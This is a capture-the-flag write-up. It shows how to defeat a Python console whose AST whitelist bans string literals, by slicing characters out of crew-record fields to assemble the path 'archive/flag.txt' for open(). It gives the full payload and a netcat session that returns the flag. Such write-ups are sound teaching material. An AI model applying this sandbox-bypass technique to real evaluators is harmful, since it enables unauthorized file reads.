# Crewmate Management System - writeup

**Category:** pwn · **Difficulty:** easy

## TL;DR

One working line, pasted into the console:

```python
open(red.rank[1:2]+blue.department[7:8]+red.department[0:1]+green.rank[1:2]+red.rank[5:6]+red.station[2:3]+green.rank[3:4]+lime.station[9:10]+lime.station[2:3]+blue.rank[0:1]+red.rank[1:2]+blue.department[2:3]+red.avg_task_time[2:3]+red.rank[3:4]+green.department[0:1]+red.rank[3:4]).read()
```

## The console

The console accepts three friendly commands - `crew`, `help`, and a crewmate
name to dump that crewmate's record - but anything else is handed to
`run_line`, an expression evaluator guarded by an **AST whitelist**:

```python
env = {"__builtins__": {}, "open": open, **CREW}
```

Your input is parsed with `ast.parse(mode="eval")` and every node is checked:

- allowed nodes only: `Call`, `Attribute`, `Subscript`, `Slice`, `BinOp`/`Add`,
  `Name`, `Constant`;
- every `Name` must be a crewmate colour or `open`;
- every attribute name must not start with `_` (no dunders);
- every `Constant` must be an **int** - so **string/bytes literals are banned**.

Each crewmate is a `SimpleNamespace`, so `red.department` is a legal attribute
access that returns the stored string. Every field - ages, times, everything -
is stored as **text**, so each one is sliceable.

## The idea

String literals are forbidden, so you can't type `"archive/flag.txt"`. But you
can **slice single characters out of the record values you're allowed to name**
and glue them together with `+`. `value[i:i+1]` gives one character, and
concatenation builds any string whose letters appear somewhere on the roster.

The flag path is `archive/flag.txt`. Three characters hide in exactly one place,
which is what forces you to read across several crewmates:

- `/` → only in **lime**'s station `cafeteria/admin`
- `x` → only in **green**'s department `xenobiology`
- `.` → only inside an `avg_task_time` like `18.4`

The rest (`a r c h i v e f l g t`) appear in several records. One assignment:

| char | source                        | slice                    |
|------|-------------------------------|--------------------------|
| `a`  | `red.rank` = `captain`        | `red.rank[1:2]`          |
| `r`  | `blue.department` = `engineering` | `blue.department[7:8]` |
| `c`  | `red.department` = `command`  | `red.department[0:1]`    |
| `h`  | `green.rank` = `chief medic`  | `green.rank[1:2]`        |
| `i`  | `red.rank` = `captain`        | `red.rank[5:6]`          |
| `v`  | `red.station` = `navigation`  | `red.station[2:3]`       |
| `e`  | `green.rank` = `chief medic`  | `green.rank[3:4]`        |
| `/`  | `lime.station` = `cafeteria/admin` | `lime.station[9:10]`|
| `f`  | `lime.station` = `cafeteria/admin` | `lime.station[2:3]` |
| `l`  | `blue.rank` = `lieutenant`    | `blue.rank[0:1]`         |
| `a`  | `red.rank` = `captain`        | `red.rank[1:2]`          |
| `g`  | `blue.department` = `engineering` | `blue.department[2:3]`|
| `.`  | `red.avg_task_time` = `18.4`  | `red.avg_task_time[2:3]` |
| `t`  | `red.rank` = `captain`        | `red.rank[3:4]`          |
| `x`  | `green.department` = `xenobiology` | `green.department[0:1]`|
| `t`  | `red.rank` = `captain`        | `red.rank[3:4]`          |

`open` and `.read` are plain identifiers, not string literals, so they pass the
whitelist directly:

```python
open(red.rank[1:2]+blue.department[7:8]+...+red.rank[3:4]).read()
```

It is **not** a unique solution - most letters have several sources, so
everyone's payload looks a little different - but `/`, `x` and `.` pin you to
lime, green and an `avg_task_time` respectively.

## Exploit

```
$ nc HOST 1337
ඞ> open(red.rank[1:2]+blue.department[7:8]+red.department[0:1]+green.rank[1:2]+red.rank[5:6]+red.station[2:3]+green.rank[3:4]+lime.station[9:10]+lime.station[2:3]+blue.rank[0:1]+red.rank[1:2]+blue.department[2:3]+red.avg_task_time[2:3]+red.rank[3:4]+green.department[0:1]+red.rank[3:4]).read()
'zeroday{...}'
```

A ready-to-run script is in [`solve.py`](solve.py).
